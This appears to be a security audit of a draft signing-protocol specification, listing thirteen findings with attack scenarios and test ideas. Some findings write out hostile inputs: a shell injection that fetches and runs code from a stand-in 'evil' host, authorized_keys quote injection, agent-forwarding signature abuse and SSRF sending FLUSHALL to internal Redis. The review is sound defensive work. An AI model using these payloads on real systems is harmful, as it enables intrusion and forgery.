- (a) A thief holding the cold `owner_policy` key can veto every `0x0c` recovery via `0x10` (documented: `SPEC-04 §7`, compromised owner → `seallink-end/1`). (b) A thief with the owner key can emit a retroactive `0x0b` with `h_c = reg_h`, voiding all eternal credentials (bounded only by `reg_h`/`h_seg`). (c) A transient owner-key compromise can burn the per-binding 16-slot `0x13` cap (propose+self-cancel ×16) and permanently remove the voluntary-rebind escape hatch on that binding (`SPEC-04 §6.1(i)`).

---

## W — Wire, Crypto, Constraint Algebra & Hardware Auth (sub-reviewer W, verbatim)

> Scope: `v1.0.0-draft.27` @ bff3788. Spec-only reading, limited to the allowed paths. All line anchors are `nl -ba` line numbers. SPEC-01 through SPEC-06 contain very long single lines, so one anchor can stand for a whole table row or paragraph.
> Ranked by expected severity × likelihood.
> ---

### W-01 `registry/constraints.json` machine rules contradict the normative prose (D27-FORK-2 type guard and the "schema-typed" coercion are missing), so a child grant can be wider than its parent or verifiers can split
- **Anchors:**
  - `spec/SPEC-01-wire-and-crypto.md:177-182` (SL-WIRE-016 table). `eq`/`in`/`not_in`/`range` match integers only when "`v` is a **schema-typed** non-negative `uint53` integer". `prefix`/`suffix` → `eq`/`in` narrowing is allowed "strictly when the target argument's declared schema type is `string` — NEVER on `uint53` or unknown/untyped fields".
  - `:185`: "MUST fail closed (`false` / GRANT_CHILD_WIDER) on "uint53" arguments … or on unknown/unregistered argument types".
  - `:167`, `:248`: `allowed_where_predicates` rule.
  - `registry/constraints.json:11,19,27,51`: `match_rule` uses bare `isinstance(arg, int)` with no schema-type condition.
  - `registry/constraints.json:36,44`: prefix/suffix `narrowing_rule` accepts `eq`/`in` children with no argument-type condition.
  - `registry/actions.json:24-35`: `mail/list.page` is `uint53` but has no `allowed_where_predicates` entry.
  - `schemas/runner-contract.schema.json` `ActionProfileOverride.arg_types` (enum `string|uint53`; arguments may be left untyped).
  - `spec/SPEC-06-grants-and-delegation.md:107,112` (delegation templates) and `spec/SPEC-05-contracts-and-credentials.md:36` (clause templates) both narrow through SL-WIRE-017.
  - `spec/SPEC-00-architecture.md:113` (SL-ARCH-010: "If prose, schemas, registries, and test vectors disagree, the specification release is defective").
- **Attack:** The attacker is a delegate, or a counterparty drafting a contract-bound grant.
  - Setup: a local or extension action `x.example/deploy`, with `executor_cfg.action_profiles` declaring `arg_types:{"port":"uint53"}` or leaving `port` untyped.
  - Parent capability: `"where":{"port":{"prefix":"80"}}`. Under the prose this admits nothing, because `prefix` only matches JSON strings.
  - Child capability: `"where":{"port":{"in":["80","8080","8000"]}}`. Invocation: `"arguments":{"port":8080}`.
  - A verifier that compiles the registry rules literally accepts the narrowing (every element starts with "80"). At Step 11d it then matches the integer 8080 against `"8080"` and admits.
  - A prose-faithful verifier returns `GRANT_CHILD_WIDER`.
  - Variant 1, untyped integer arguments with no delegation: `not_in(["5"])` against `6` admits under the registry and refuses under the prose (prose requires "schema-typed"). The same split applies to `eq`, `in` and `range`.
  - Variant 2: read "every predicate operator used in `where` MUST be listed in that action's `allowed_where_predicates`" as membership in the union of all listed operators. Then `mail/list` with `where.page={"prefix":"1"}` passes Step 9b.5 (prefix is listed for `folder`), and the same widening reaches a registered action.
- **Property violated:** Monotonic attenuation (SL-ARCH-005, SL-WIRE-017). Identical verdicts across conforming verifiers (SL-ARCH-010).
- **Why the spec permits it:** There are two executable rule sets.
  - Prose: "permitted ONLY when the constrained argument `k` has declared schema type "string"".
  - Registry: `"(child.op == 'eq' and isinstance(child.operand, str) and child.operand.startswith(parent.operand)) or (child.op == 'in' and all(v.startswith(parent.operand) for v in child.operand))"`.
  - Prose requires a "schema-typed" integer; the registry only tests `isinstance(arg, int)`.
  - The `allowed_where_predicates` check never says the operator list is per argument.
- **Expected vs required verifier behaviour:**
  - Required: `GRANT_CHILD_WIDER` for prefix/suffix → eq/in narrowing on `uint53` or untyped arguments. FAIL / `INVOKE_CONSTRAINT_FAILED` for untyped integers against `eq`/`in`/`not_in`/`range`. `WIRE_CONSTRAINT` for any predicate on an argument absent from `allowed_where_predicates`.
  - A registry-faithful verifier admits.
- **Severity guess:** HIGH. This is a normative source-of-truth contradiction that decides admit or refuse in delegation and contract-template narrowing, and SL-ARCH-010 makes it a release defect. Clean-room implementers are likely to port the machine-readable rules.
- **Phase-2 test idea:**
  - `invocation` runner with `action_profiles["x.example/deploy"].arg_types={port:"uint53"}`, plus a second case with `port` untyped. Depth-2 chain: parent `prefix("80")`, child `in(["80","8080"])`, invocation `port:8080`. Expect `GRANT_CHILD_WIDER`.
  - Standalone `predicate_matches` cases, all expected FAIL: `{"eq":"5"}` against untyped `5`; `{"not_in":["5"]}` against untyped `6`; `{"range":["0","9"]}` against untyped `3`.
  - `mail/list` grant with `where.page={"eq":"1"}`: expect `WIRE_CONSTRAINT`.

### W-02 Blind-signing wrappers let third parties mint valid SealLink signatures: `ssh-ed25519` "stock ssh-keygen over the raw digest", forwarded ssh-agent, and WebAuthn challenges chosen by page script
- **Anchors:**
  - `SPEC-01:64`: "Directly compatible with stock OpenSSH `ssh-keygen -Y sign -n seallink-v1` over the raw 32-byte `digest`".
  - `SPEC-01:262` (§8): "never sign an opaque caller-supplied 32-byte digest".
  - `SPEC-01:63`: `ed25519` is PureEdDSA over `M = digest`. `SPEC-01:89`: the FIDO2 challenge equals the digest.
  - `SPEC-01:100`: `presence:"declared"` lets any non-FIDO2 key reach `ceiling == 2`.
  - `SPEC-03:178`: "clients MUST derive `service_id` directly from the authenticated transport channel … NEVER blindly echoing".
  - `registry/key-roles.json` (`auth` and `device` derivation recommendations, which include "OpenSSH ssh-agent").
  - `profiles/drafts/PROFILE-ssh-v1.md:108`: the owner's `sets.devices` key (`ssh-ed25519`/`ed25519`) doubles as the OpenSSH login key.
  - `PROFILE-ssh-v1.md:217`: only a host-side "SHOULD disable AllowAgentForwarding".
- **Attack:**
  - (a) Agent forwarding. The owner connects with `ForwardAgent yes` to any host the attacker controls; it need not be a SealLink host.
    - The attacker issues `SSH2_AGENTC_SIGN_REQUEST` with data = `"SSHSIG"‖string("seallink-v1")‖string("")‖string("sha512")‖string(SHA512(D))`.
    - Here `D = H_tag("seallink-owner-command/1", JCS({"command":"policy-apply","level":2,"target_executor":…}))`. For keys enrolled as `alg:"ed25519"`, the data is just the 32-byte `D`.
    - The agent signs without parsing the data. The result is a valid L2 owner command, invocation, or auth-challenge.
  - (b) Relay phishing with stock tooling.
    - evil.example fetches a genuine `seallink-auth-challenge/1` from bank.example (`service_id:"bank.example"`) and writes its 32-byte digest to `login.bin`.
    - It tells the victim to "sign in" with `ssh-keygen -Y sign -n seallink-v1 -f ~/.ssh/id_ed25519 login.bin`.
    - The signature verifies at bank.example. The victim's tooling never saw `service_id`.
  - (c) Any script running on an `expected_hosts` origin (XSS or supply-chain compromise on the owner console) calls `navigator.credentials.get({challenge:D_ownercmd})`. The authenticator shows only the RP name, so a `presence:"up"` L2 device signs.
- **Property violated:** Signer intent and "no blind digest signing" (§8). Relay-phishing resistance of the auth challenge (SPEC-03 §5). Device-key isolation (SL-ARCH-006).
- **Why the spec permits it:**
  - The MTI wrapper is designed to sign an opaque 32-byte file.
  - One namespace, `seallink-v1`, covers every object type.
  - `declared` presence grants L2 to software keys.
  - The §8 MUST is unverifiable by any verifier and is directly contradicted by the `ssh-keygen` claim.
- **Expected vs required verifier behaviour:** Verifiers must, and will, admit these: they are cryptographically valid. The only possible defence is normative signer-side rules, which are absent. Examples: forbid agent-held or unconfirmed keys at L2, require `ssh-add -c` or `-h` destination constraints, or embed a human-readable preimage.
- **Severity guess:** HIGH. This is practical forgery of L2 owner commands and of foreign-service logins through common SSH and WebAuthn workflows, with no protocol-level mitigation.
- **Phase-2 test idea:**
  - Load an Ed25519 key into `ssh-agent`. Enroll it as `sets.devices {alg:"ssh-ed25519",presence:"declared",ceiling:2}`.
  - Get a signature through a raw agent sign request over the 103-byte preimage of an attacker-chosen `policy-apply`. Run the `owner_command` runner and expect ADMIT, which demonstrates the gap.
  - `auth_challenge` runner: a challenge for `service_id:"bank.example"` whose digest file was signed with `ssh-keygen -Y sign` at a third party's request. Expect ADMIT.

### W-03 PROFILE-ssh `ssh/exec`: `prefix` applied to shell command strings, unspecified `authorized_keys` quoting, `principal` not bound to the target user, and client-asserted `source_cidr`
- **Anchors:**
  - `profiles/drafts/PROFILE-ssh-v1.md:181`: target `ssh:id/<host>:<user>`.
  - `:184`: `principal: eq/in`.
  - `:185`: "`command_prefix`: `prefix` / `eq` (forced command restriction for `ssh/exec`, e.g., "systemctl restart app")".
  - `:186-188`: `allow_pty`, `allow_port_forwarding`, `source_cidr: in/eq`.
  - `:206-207`: the ticket is keyed by `(principal, ssh_pubkey_fingerprint)`; the stager "outputs a single locked-down OpenSSH `authorized_keys` line with synthesized restrictions (`restrict,no-port-forwarding,command="..."`)".
  - `SPEC-01:173`: only the mail fields are server-observed.
  - `SPEC-01:180` and `registry/constraints.json:37`: `prefix` is intended for "canonical normalized paths, git refs, URI hierarchies".
- **Attack:** A contractor holds a grant for `ssh/exec` with `where:{command_prefix:{prefix:"systemctl restart app"},allow_port_forwarding:{eq:false}}`.
  - Shell injection: invoke with `command_prefix:"systemctl restart app; curl -s https://evil/x|sh"`. The prefix matches, and sshd runs the forced command through the user's shell, so the contractor gets arbitrary execution.
  - Quote injection: invoke with `command_prefix:"systemctl restart app\",port-forwarding,permitopen=\"10.0.0.5:6379"`. The emitted line becomes `restrict,no-port-forwarding,command="systemctl restart app",port-forwarding,permitopen="10.0.0.5:6379" ssh-ed25519 …`. Later options override `restrict`, so forwarding comes back on despite `allow_port_forwarding:eq(false)`.
  - Principal swap: if the stager indexes the ticket by `arguments.principal` instead of the target's user, then `target:"ssh:id/prod:deploy"` with `principal:"root"` (and no `where.principal`) yields a root login.
  - `source_cidr` is supplied by the client (for example `"10.0.0.0/8"`), and `eq`/`in` cannot express "observed source IP is inside this CIDR".
- **Property violated:** Mechanical effect bounds (SL-ARCH-004/005). Host least privilege.
- **Why the spec permits it:**
  - A string-prefix predicate is placed on a field the shell interprets.
  - No escaping is specified for the synthesized `authorized_keys` line.
  - `principal` is not required to equal the user in the target.
  - `source_cidr` is not declared server-observed.
- **Expected vs required verifier behaviour:** By intent, refuse anything beyond the literal command, with forwarding disabled and the principal fixed by the target. As written, the profile admits.
- **Severity guess:** HIGH for anyone deploying this draft (root code execution, or forwarding to internal hosts). Because the profile is a non-normative exploratory draft, real-world likelihood is lower.
- **Phase-2 test idea:** `invocation` runner with a local `action_profiles["ssh/exec"]` (all arguments typed `string`) and the grants and invocations above. Expect ADMIT, which confirms the constraint layer cannot stop this. Then review the profile for an escaping and principal-binding rule before promotion.

### W-04 Denylist predicates over identifiers with several spellings are bypassable (exact code-point `not_in` against case-insensitive or aliasing back-ends)
- **Anchors:**
  - `SPEC-01:21`: "No Unicode normalization is performed; string equality is exact code-point equality".
  - `SPEC-01:179`: `not_in` match.
  - `registry/constraints.json:27-29`: "Finite denylist of forbidden string … values".
  - `registry/actions.json:101`: `mail/send.to` allows `not_in`. `:32`, `:63`: `folder` allows `not_in`/`prefix`.
  - `schemas/profile-mail.schema.json:13-17`: `SingleAddrSpec` local part `[A-Za-z0-9.!#$%&'*+/=?^_`{|}~-]+` (mixed case, `+`, and dots all allowed).
  - `profiles/PROFILE-mail-v1.md:76-80`. Only `mail/read` binds `folder` to server metadata (`:86`).
- **Attack:**
  - Recipient denylist: a grant to an agent allows `mail/send` with `where:{to:{not_in:["ceo@example.com","press@example.com"]}}`. The agent sends to `"CEO@example.com"` or `"ceo+x@example.com"`. Both pass `not_in` and the schema, and the MTA delivers to the forbidden mailbox.
  - Folder denylist: `mail/list` with `folder:{not_in:["INBOX"]}` and the argument `folder:"inbox"`. IMAP treats INBOX case-insensitively (RFC 3501). NFC versus NFD spellings of a Unicode folder name work the same way.
  - Domain denylist: `sender_domain:{not_in:["evil.com"]}` is bypassed by `sub.evil.com`. The algebra has no negative-suffix operator.
- **Property violated:** Constraint soundness: the grant's restriction does not bound the effect.
- **Why the spec permits it:**
  - Comparison is exact code-point equality.
  - `not_in` is offered on fields whose schema admits many spellings of one identity.
  - No canonicalization rule exists, and `mail/send.to` and `mail/list.folder` are not bound to anything on the effect side.
- **Expected vs required verifier behaviour:** By intent, refuse. In practice, conforming verifiers admit.
- **Severity guess:** MEDIUM. A direct policy bypass (exfiltration to forbidden recipients, listing forbidden folders) for any grant that relies on a denylist; trivial to exploit.
- **Phase-2 test idea:** `invocation` runner: a `mail/send` grant with `to:not_in(["ceo@example.com"])`, invoked with `"CEO@example.com"` and with `"ceo+a@example.com"`. Expect ADMIT, which confirms the gap. Run the `mail/list` analogue with `folder:"inbox"`.

### W-05 `min_presence` against an omitted `presence` (non-FIDO2 `AuthEntry`) has no defined rank, allowing a UV-floor bypass and wider recipient rules in children
- **Anchors:**
  - `SPEC-01:103-105`: for non-FIDO2 keys `presence` "MUST BE OMITTED". The order "`none (0) < declared (1) < up (2) < uv (3)`" has no entry for "omitted".
  - `SPEC-06:24`: "when `min_presence` is set (or `entry.presence ∈ {"up","uv"}`) enforces `entry.presence >= min_presence` and authenticator-asserted `UP`/`UV` flags".
  - `SPEC-06:114`: only `exact_key` defines "`omitted (0)`".
  - `SPEC-06:115-116`: `exact_name` and `member_class` require "`child.min_presence >= rule.min_presence`", with an absent child value undefined.
  - `schemas/grant.schema.json:89`: a description only, which does not validate: "Optional min_presence requires an authenticator-asserted fido2-* sets.auth key". Also `:95`, `:462`, `:477`.
  - `PROFILE-ssh-v1.md:114`: root access relies on `min_presence:"uv"`.
- **Attack:**
  - (1) A grant has `recipient:{mode:"name",name:"id/bob",…,min_presence:"uv"}` for root `ssh/session`. Bob's `sets.auth` also holds a hot `ssh-ed25519` or `bip340` key with no `presence`. The attacker steals that laptop key, signs the invocation, and presents that entry's `AuthEntryProof`. Some verifiers admit: those that compare only when `entry.presence` exists, or check UP/UV only when `alg ∈ fido2-*`.
  - (2) A template has `recipient_rule:{mode:"exact_name",…,min_presence:"up"}`. The delegate issues a child grant whose `recipient` omits `min_presence`. If an absent value is treated as passing, the child is accepted and case (1) applies.
- **Property violated:** Monotonic presence minimums (SL-ARCH-005). The grant issuer's UV requirement.
- **Why the spec permits it:** The step algorithm never says "refuse non-FIDO2 entries when `min_presence` is set". That appears only in a schema `description`, and "omitted" is ranked only for `exact_key`.
- **Expected vs required verifier behaviour:** Required (by the schema description and the `exact_key` analogy): `WIRE_SIGNATURE` for case (1), `GRANT_CHILD_WIDER` for case (2). A plausible implementation admits.
- **Severity guess:** MEDIUM. Bypasses the strongest authentication requirement on privileged grants. Needs compromise of a weaker key belonging to the recipient, or a cooperating delegate.
- **Phase-2 test idea:**
  - `invocation` runner: mode `name` with `min_presence:"uv"`, an `AuthEntry {alg:"ssh-ed25519"}` with a valid SSHSIG, and `webauthn-fido2` enabled. Expect `WIRE_SIGNATURE`.
  - Template `exact_name` with `min_presence:"up"` and a child grant that omits it. Expect `GRANT_CHILD_WIDER`. Repeat for `member_class`.

### W-06 Point and signature encoding aliases slip past canonical de-duplication (P-256 `x ≥ p`, Ed25519 mixed-order keys, `R = O`, high-S), so one key can fill two seats and verifiers can split
- **Anchors:**
  - `SPEC-01:62`: p256 is a "valid compressed SEC 1 point", with no explicit `x < p`. Compare `:63` (Ed25519 "y < p", `P != O`, `[L]P == O` for both `A` and `R`) and `:68` (x25519 "u < 2^255 - 19").
  - `SPEC-01:65`: low-S for fido2-es256.
  - `SPEC-01:125`, `:245`: de-duplication on raw bytes, `pk[1:]` for P-256 and `pk[:31]‖(pk[31]&0x7f)` for Ed25519.
  - `schemas/common.schema.json` `P256Pubkey66`: regex `^0[23][0-9a-f]{64}$` only.
  - `registry/crypto-algorithms.json` (p256 entry).
  - `schemas/grant.schema.json` recipient `mode:"group"` (a `DeviceThresholdPolicy`).
  - `CONFORMANCE.md:50`: the reference verifier is "pure-Python".
- **Attack:**
  - P-256 alias: grind a P-256 key with `x < 2^224−2^192−2^96+1` (about 2^32 key generations). Publish `02‖hex(x+p)` next to `02‖hex(x)`, with the same parity, so it is the same point in decoders that reduce mod p or skip the range check.
  - In a two-person-rule group recipient `{"threshold":{"alg":"p256","m":2,"pks":["02<x>","02<x+p>"]}}`, de-duplication sees different `pk[1:]` bytes and passes. In a lax verifier one signature satisfies both seats; a strict SEC1 verifier returns `WIRE_KEY`.
  - Ed25519 mixed-order key `A+T8`: accepted by libraries whose "strict" mode only rejects small-order points. Its signatures verify when `8 | k`, which takes about 8 grinding attempts.
  - Ed25519 `R = identity` with `S = k·a mod L`: accepted by verifiers that only compare the encoding of `[S]B−[k]A` with `R`.
  - Cofactored versus cofactorless verification equations disagree.
  - High-S P-256 or fido2-es256 signatures are accepted by normalizing libraries.
  - secp256k1 `ScriptPolicy` keys of the form `02‖(x+p)` look valid to a lax WIRE_KEY check but cannot be spent on chain.
- **Property violated:** SL-WIRE-013 pairwise-distinct canonical point identity. Deterministic `WIRE_KEY` and `WIRE_SIGNATURE` across implementations.
- **Why the spec permits it:** Canonical encoding is spelled out for Ed25519 and x25519 but only implied, through "valid SEC 1", for P-256 and secp256k1. De-duplication is defined on raw bytes, not on decoded points.
- **Expected vs required verifier behaviour:**
  - Required: `WIRE_KEY` for `x ≥ p`, mixed-order, and identity points; `WIRE_SIGNATURE` for high-S and `R = O`.
  - A lax verifier admits, and one signer satisfies `m = 2`.
- **Severity guess:** MEDIUM. Consensus split on arbitrary signed objects, and threshold dilution in lax stacks, where hand-rolled decompression is common.
- **Phase-2 test idea:** `wire_raw` vectors, each with its expected result:
  - Group policy `["02<x>","02<x+p>"]` with a ground key → `WIRE_KEY`.
  - Ed25519 key `A+T8` with a valid cofactorless signature (`k ≡ 0 mod 8`) → `WIRE_KEY`.
  - Ed25519 signature with `R = 0100…00` → `WIRE_SIGNATURE`.
  - p256 signature with `s` replaced by `n−s` → `WIRE_SIGNATURE`.
  - `ScriptPolicy` key `02‖(x+p)` → `WIRE_KEY`.

### W-07 JCS orders keys by UTF-16 code unit, and `in`/`not_in` operands are ordered the same way; on maps with unconstrained keys this splits verifiers, permanently for name values via `nostr.names`
- **Anchors:**
  - `SPEC-01:22`: "object keys sorted by UTF-16 code units".
  - `SPEC-01:173`, `:248`: `in`/`not_in` operands "strictly sorted ascending in UTF-16 code units".
  - Maps with no `propertyNames`: `schemas/name-value.schema.json` `nostr.names`; `schemas/common.schema.json` `Capability.where` and `ClaimValue`; `schemas/credential.schema.json` `claims`; `schemas/log.schema.json` `ArtifactIdentity.params`; and `Invocation.arguments`.
  - `SPEC-03:13`: the name value is Restricted JCS. `SPEC-03:44`: superseded values must still be valid Restricted JCS.
- **Attack:**
  - The name owner publishes `{"m":{…},"nostr":{"names":{"_":"<k>","😀":"<k>","～":"<k>"}}}`.
  - UTF-16 order puts U+1F600 (D83D…) before U+FF5E. UTF-8 byte order and code-point order put U+FF5E first.
  - Verifiers that sort by byte or code point (Go `sort.Strings`, Rust `BTreeMap<String>`, Python `sorted`) re-serialize differently and return `WIRE_NOT_CANONICAL`, then `NAME_VALUE_INVALID` for every later object from that name. UTF-16-correct verifiers accept.
  - Because superseded values must stay valid, the split outlives later updates.
  - The same trick works on grants (`where` keys or `in` operands such as `["😀","～"]`) and credentials (`claims` keys). An issuer can choose which verifier family accepts.
- **Property violated:** Deterministic canonicalization (SL-WIRE-006). Identical verdicts.
- **Why the spec permits it:** UTF-16 ordering is mandated while key sets are unconstrained, and nothing restricts keys to ASCII or the BMP below U+D800.
- **Expected vs required verifier behaviour:** Required: accept, because the input is canonical under UTF-16. Implementations that sort by code point refuse.
- **Severity guess:** MEDIUM. A deterministic split the attacker can choose to trigger, and an interoperability trap for honest non-ASCII claims.
- **Phase-2 test idea:** A `name_resolve` case with the value above; a `wire_raw` grant with `where` keys `"😀"` and `"～"`; an `in` operand array `["😀","～"]`. Expect accept. Run against several clean-room stacks.

### W-08 `statement-head`: an older role statement this verifier never saw rolls back a newer device statement, and different endpoint spellings split the anti-rollback scope
- **Anchors:**
  - `SPEC-03:102`: role rule "`seq >= prev_role_seq` (and at equal `seq`, `statement_id` MUST equal the latest committed head so old `role` statements cannot roll back a newer `device` statement…)".
  - `SPEC-06:211`: "`role` bounded below by `prev_role`".
  - `SPEC-03:95`: `canonicalize_endpoint` normalizes only URI forms.
  - `SPEC-01:235`: rule (4) covers bare `<host>:<digits>`, rule (5) a bare FQDN, rule (3) `ssh://`.
  - `SPEC-03:111-113`: `transport-binding`, `identity-link` and `profile-section` have an optional `seal`.
- **Attack:**
  - Setup: local verifier V's journal has role head `(6,R6)` and device head `(10,D10)`, where D10 is a newer `identity-link` (roles downgraded) or a new host-key binding. The latest head is D10.
  - The attacker replays the owner's older role statement `R8` (`seq 8`, same scope, still inside `[not_before,not_after)`, no seal or seal unspent), which V never saw.
  - `8 ≥ prev_role 6`, and the sequences are not equal, so no head-id check runs. V admits R8 and sets the latest head to R8, rolling back D10.
  - Scope splitting: `prod.example:22`, `ssh://prod.example` and `prod.example` all name one SSH server but produce three `subject_scope_key`s. Email local-part case (`Alice@` versus `alice@`) does the same.
  - A compromised L≥1 device, or a stale statement, can live in a parallel scope that the owner's next statement never supersedes.
- **Property violated:** Anti-rollback (SL-IDEN-008 and SPEC-03 statement-head monotonicity).
- **Why the spec permits it:** The stated guarantee ("old role statements cannot roll back a newer device statement") is enforced only when the sequence numbers are equal. The scope key is not canonical across the endpoint grammar's alternative forms.
- **Expected vs required verifier behaviour:** By the stated guarantee, `MANIFEST_ROLLBACK`. As written, admit.
- **Severity guess:** MEDIUM. Rollback of host keys and relationship statements on local verifiers. Needs an intercepted older statement, and seals are optional.
- **Phase-2 test idea:** `statement` runner with a journal seeded with role and device heads `(6,R6)` and `(10,D10)`, then present R8 with `seq 8`; expect `MANIFEST_ROLLBACK`. Separately, two `transport-binding` statements with endpoints `prod.example:22` and `ssh://prod.example`; check whether both remain current.

### W-09 PROFILE-ssh Model B depends on `required_roles`, which core `RecipientRule` cannot express, and the staged ticket is not bound to the signed invocation
- **Anchors:**
  - `PROFILE-ssh-v1.md:113`: "`RecipientRule(mode = "member_class", operator = NamePin(id/acme), required_roles = ["ssh.prod.sre"])`".
  - `schemas/grant.schema.json:466-478`: `member_class` has `additionalProperties:false` and `operators[]`, with no `required_roles`.
  - `SPEC-06:116`: `member_class` matches any "live unspent membership".
  - `SPEC-03:92`: `roles[]` is "strictly informational metadata".
  - `PROFILE-ssh-v1.md:205-207`: ticket keyed by `(principal, ssh_pubkey_fingerprint)`; `:184-188`: none of the `where` arguments binds the SSH transport key.
- **Attack:**
  - Roles: a profile-conformant grant with `required_roles` fails schema validation (`WIRE_MEMBER`). Implementers therefore drop it, and any `id/acme` member, whatever their role (for example `ssh.prod.ro`), can receive the template's sre/deploy capabilities from the delegate.
  - Ticket theft: a malicious bastion hosting the "companion HTTPS pre-auth endpoint", or any party that sees the victim's signed invocation, submits it first together with its own SSH key fingerprint. The nonce is consumed, and the attacker's key gets the 30-second ticket for that principal.
- **Property violated:** Role scoping. Binding between the authenticated SealLink principal and the SSH transport key.
- **Why the spec permits it:** The profile assumes a field that the closed schema lacks, and the fingerprint used to index the ticket is not part of the signed `arguments`.
- **Expected vs required verifier behaviour:** By intent, refuse non-sre members and bind the ticket to the signer's key. As written, admit.
- **Severity guess:** MEDIUM. Fleet-wide privilege escalation or session theft, in a non-normative draft.
- **Phase-2 test idea:** Schema-validate the profile's example `RecipientRule`; expect `WIRE_MEMBER`, which proves the profile cannot be expressed. Then run an `invocation` with a `member_class` template and a member entry whose `roles:["ssh.prod.ro"]`; expect ADMIT, which proves the role is unenforced.

### W-10 PROFILE-sso Mode A2: RP-signed challenges delivered by URL allow a session swap (login CSRF), and the flow does not fit the core `expected_hosts` derivation
- **Anchors:**
  - `profiles/drafts/PROFILE-sso-v1.md:48`: "delivers it via an explicit RP-signed challenge request (or window.postMessage…)".
  - `:49-51`: the portal displays the request and posts to the callback.
  - `:53`: expected `origin == "https://auth.alice.me"`.
  - `SPEC-03:186`, step (8): a bare host `service_id` parses as a web origin, then "require `svc_h == sig_rp_id` or … endswith", otherwise `AUTH_CHALLENGE_INVALID`.
  - `SPEC-01:93`, rule (ii).
- **Attack:**
  - The attacker starts a login at shop.example as "alice" in their own browser. They receive an RP-signed challenge whose `audience` is bound to the attacker's session state.
  - They send the victim `https://auth.alice.me/#req=<signed request>`. The portal checks the RP signature and honestly displays "Sign in to: shop.example".
  - Alice approves with Face ID. The portal POSTs from Alice's browser to `https://shop.example/auth/callback`.
  - shop.example matches `nonce` and `audience`, which belong to the attacker's session, so that session becomes Alice's.
  - Separately: with `expected_origin_hosts` omitted, `service_id:"shop.example"` and `rp_id:"auth.alice.me"` fail step (8). Mode A2 works only with per-user explicit host configuration derived from presenter data, which pushes implementers toward the fallback that D25-FIX-13/H04 forbids.
- **Property violated:** Binding the authentication to the initiating browser session. SL-ARCH-001 (pins come only from local configuration).
- **Why the spec permits it:** The profile allows URL-delivered RP-signed requests with no rule that the callback must arrive in the browser that initiated the login, and it never mentions the explicit `expected_origin_hosts` the core needs.
- **Expected vs required verifier behaviour:** Refuse a callback whose browser session ≠ `audience` session. The profile is silent on this.
- **Severity guess:** MEDIUM. Account takeover on relying parties through a convincing, honest prompt. Non-normative draft.
- **Phase-2 test idea:** `auth_challenge` runner with `service_id:"shop.example"`, `rp_id:"auth.alice.me"`, `expected_rp_id` set and `expected_origin_hosts` omitted: expect `AUTH_CHALLENGE_INVALID`. With `expected_origin_hosts:["https://auth.alice.me"]`: expect ADMIT. Treat the session swap as a design-review item.

### W-11 SL-IDEN-003 disjointness covers only `bip340` set entries, so the same p256, ed25519, ssh-ed25519 or fido2 key can sit in both `sets.auth` and `sets.devices` (L2)
- **Anchors:**
  - `SPEC-03:43`: "any disclosed `bip340` entry inside salted `sets.auth` or `sets.devices` MUST be pairwise disjoint across roles".
  - `SPEC-00:54` (SL-ARCH-006): "owner-control device keys (`sets.devices`) NEVER authenticate to foreign verifiers".
  - `registry/key-roles.json`: `auth` and `device` use the same algorithm families.
  - `PROFILE-ssh-v1.md:108`.
- **Attack:** The owner enrolls the same `ssh-ed25519` or `p256` key K in `sets.auth`, to sign in to foreign services, and in `sets.devices` with ceiling 2. Any foreign service that obtains signatures from K (see the W-02 wrappers), or a compromise of K as an "auth" key, gives L2 control of the owner's executors. Verifiers cannot notice, because each context discloses only one set's entry and the rule is bip340-only.
- **Property violated:** SL-ARCH-006 strict key-role separation.
- **Why the spec permits it:** The disjointness MUST is scoped to `bip340`. Non-bip340 reuse is neither forbidden as a wallet obligation nor checkable.
- **Expected vs required verifier behaviour:** By SL-ARCH-006, refuse. In practice, admit.
- **Severity guess:** MEDIUM. Collapses the device/auth boundary. Depends on the user reusing keys, which the SSH draft effectively encourages.
- **Phase-2 test idea:** An `owner_command` signed by a p256 device key K whose identical K also appears in a disclosed `sets.auth` entry in the same bundle. Expect a refusal if any cross-set check exists; the reference will likely admit.

### W-12 `magnet:` and `ipfs:` locators: P2P peer discovery is outside the SSRF rules
- **Anchors:**
  - `SPEC-01:237`, `:239`.
  - `registry/locator-schemes.json`: the magnet entry bans only `tr/ws/xs/as/x.pe/mt`, and the rules `pin_resolved_ip_on_connect` and `revalidate_after_dns_and_redirects` are HTTP-centric.
  - `SPEC-03:91`: rendering clients fetch avatars from `locators`.
- **Attack:**
  - A card sets `avatar.locators:["magnet:?xt=urn:btih:<40 hex encoding the 20 bytes \"\r\nFLUSHALL\r\n…\">"]`.
  - A client that resolves magnet links with a standard BitTorrent stack joins the DHT.
  - The attacker's peer sends PEX entries `10.0.0.5:6379`, `127.0.0.1:11211` and `169.254.169.254:80`. The client connects and sends the BitTorrent handshake, which carries the 20 attacker-chosen infohash bytes. A Redis inline parser then runs `FLUSHALL`, and the client can be used to port-scan the internal network.
  - IPFS works the same way: provider records advertise `/ip4/10.x/tcp/…` multiaddrs, which a local IPFS node dials.
- **Property violated:** SSRF safety of "safe-by-design" locators (SPEC-01 Step 9b.2, registry `ssrf_protection_rules`).
- **Why the spec permits it:** Validation applies to the URI and to DNS-resolved IPs only, while peer addresses learned at runtime from DHT, PEX, LSD or provider records are never constrained.
- **Expected vs required verifier behaviour:** By intent, peer-supplied non-public addresses must never be dialled. The spec is silent.
- **Severity guess:** MEDIUM. A cross-protocol request into a client's internal network, if implementers use stock BitTorrent or IPFS stacks.
- **Phase-2 test idea:** Not reachable by the pure verifier. Check that the normative fetch rules extend to P2P peers, and consider a harness with a stub DHT/PEX peer advertising RFC 1918 endpoints.

### W-13 The ClauseObject LF exception is decided by shape, so it collides with untyped name-value objects
- **Anchors:**
  - `SPEC-01:21`: LF is allowed for a "standalone untyped `ClauseObject` (`text` ONLY, when neither "type" nor "payload" is present and keys are a subset of {"text","title","machine_terms"})", while "name-value objects … have NO `\n` exception".
  - `SPEC-05:30`: the `allow_untyped` clause path.
  - `SPEC-03:13`, `:44`: superseded name values must be "valid UTF-8/Restricted JCS".
- **Attack:** The name owner writes a historical update whose value is `{"text":"a\nb"}` (bytes `7b2274657874223a22615c6e62227d`), then normal values. A validator that applies the shape rule accepts the LF; a context-aware validator (one that knows this is a name value) returns `WIRE_STRING`, so name resolution fails permanently there and succeeds elsewhere.
- **Property violated:** Deterministic Restricted-JCS validation and name resolution.
- **Why the spec permits it:** The exception is triggered by the object's shape, but excluded by its context, and the two rules overlap exactly on clause-shaped name values.
- **Expected vs required verifier behaviour:** Unspecified (it should be decided by context). Implementations differ.
- **Severity guess:** LOW. Needs an attacker-owned name, and the result is a split, not a forgery.
- **Phase-2 test idea:** A `name_resolve` case whose history contains that value. The same bytes through `raw_wire` with `allow_untyped:true`.

